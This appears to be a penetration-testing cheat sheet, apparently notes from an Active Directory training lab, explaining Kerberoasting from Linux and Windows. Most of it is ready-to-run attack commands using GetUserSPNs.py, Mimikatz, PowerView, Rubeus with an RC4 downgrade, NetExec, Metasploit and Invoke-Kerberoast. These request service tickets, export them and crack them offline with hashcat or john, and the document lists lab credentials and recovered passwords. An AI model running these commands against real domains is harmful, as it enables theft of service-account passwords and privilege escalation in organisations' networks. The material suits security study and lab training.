## Kerberoasting - from Linux

**What is it?** Attack to steal service account passwords. When you request access to a service (like SQL Server), Kerberos gives you a TGS (Ticket Granting Service) ticket. This ticket is like a temporary pass encrypted with the service account's password. You steal the ticket and crack it offline to get the password. Any normal domain user can request TGS tickets - it's how Kerberos works. The ticket is encrypted using the service account's password hash. You crack it offline on your own machine, so no alerts are triggered. Service accounts usually have weak passwords and high privileges.

**The Vulnerability:** Kerberos was designed to allow any authenticated user to request service tickets for legitimate access. However, it doesn't verify if the user actually needs access to that service. The weakness is that service account passwords are used to encrypt tickets, and many organizations use weak/reused passwords for service accounts. Since cracking happens offline, there's no way for defenders to detect the attack until the password is compromised and used.

**How to exploit:**
```bash
# 1. Identify hte list of all service accounts
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend

# 2. Request TGS ticket for target service account
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/forend -request-user SAPService -outputfile sapservice_tgs

# 3. Crack the ticket offline with hashcat
hashcat -m 13100 sapservice_tgs /usr/share/wordlists/rockyou.txt
```

**Example:** Creds: forend:Klmcargo2 → Target: SAPService (Account Operators) → Result: SAPService:!SapperFi2

---

## Kerberoasting - from Windows

**What is it?** Same attack as Linux version but performed from a Windows machine using PowerShell, Mimikatz, PowerView, or Rubeus. Multiple methods exist ranging from manual extraction to fully automated tools.

**The Vulnerability:** Same as Linux - any domain user can request service tickets. Windows machines have built-in tools (setspn.exe) and .NET classes that make requesting tickets native functionality. Defenders often don't distinguish between legitimate and malicious ticket requests.

**How to exploit:**

**Method 1: Semi-Manual (PowerShell + Mimikatz)**
```powershell
# 1. List SPNs
setspn.exe -Q */*

# 2. Request ticket using .NET
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/DEV-PRE-SQL.inlanefreight.local:1433"

# 3. Extract with Mimikatz
mimikatz # base64 /out:true
mimikatz # kerberos::list /export

# 4. Convert and crack
cat encoded_file | base64 -d > sqldev.kirbi
python2.7 kirbi2john.py sqldev.kirbi
sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$\*\1\*\$\2/' crack_file > sqldev_tgs_hashcat
hashcat -m 13100 sqldev_tgs_hashcat /usr/share/wordlists/rockyou.txt
```

**Method 2: Automated with PowerView**
```powershell
# 1. Import and list SPNs
Import-Module .\PowerView.ps1
Get-DomainUser * -spn | select samaccountname

# 2. Target specific user
Get-DomainUser -Identity sqldev | Get-DomainSPNTicket -Format Hashcat

# 3. Export all to CSV
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\ilfreight_tgs.csv -NoTypeInformation
```

**Method 3: Automated with Rubeus (Fastest)**
```powershell
# Get statistics
.\Rubeus.exe kerberoast /stats

# Target high-value accounts (admincount=1)
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap

# Target specific user
.\Rubeus.exe kerberoast /user:svc_vmwaresso /nowrap

# Output to file
.\Rubeus.exe kerberoast /outfile:hash.txt

# Downgrade to RC4 (faster cracking)
.\Rubeus.exe kerberoast /tgtdeleg /nowrap
```

**Method 4: NetExec (NXC - formerly CrackMapExec)**
```bash
# Kerberoast with NXC
nxc ldap 192.168.1.53 -u aarti -p Password@1 --kerberoasting hash.txt

# Crack with John
john -w=/usr/share/wordlists/rockyou.txt hash.txt
```

**Method 5: Metasploit**
```bash
use auxiliary/gather/get_user_spns
set rhosts 192.168.1.53
set domain ignite.local
set user aarti
set pass Password@1
run
```

**Method 6: PowerShell Invoke-Kerberoast**
```powershell
Powershell -ep bypass
Import-Module .\Invoke-kerberoast.ps1
Invoke-kerberoast
```

**Encryption Types:**
- **RC4 (Type 23/0x17)**: Weak, fast to crack. Hash starts with `$krb5tgs$23$*`
- **AES-256 (Type 18/0x12)**: Strong, much slower to crack. Hash starts with `$krb5tgs$18$*`
- **AES-128 (Type 17/0x11)**: Medium strength
- Rubeus can downgrade AES to RC4 using `/tgtdeleg` flag (Server 2016 and older)
- Server 2019 DCs always return strongest encryption regardless

**Example:** Creds: htb-student:Academy_student_AD! → Target: svc_vmwaresso (vmware/inlanefreight.local) → Result: svc_vmwaresso:Virtual01
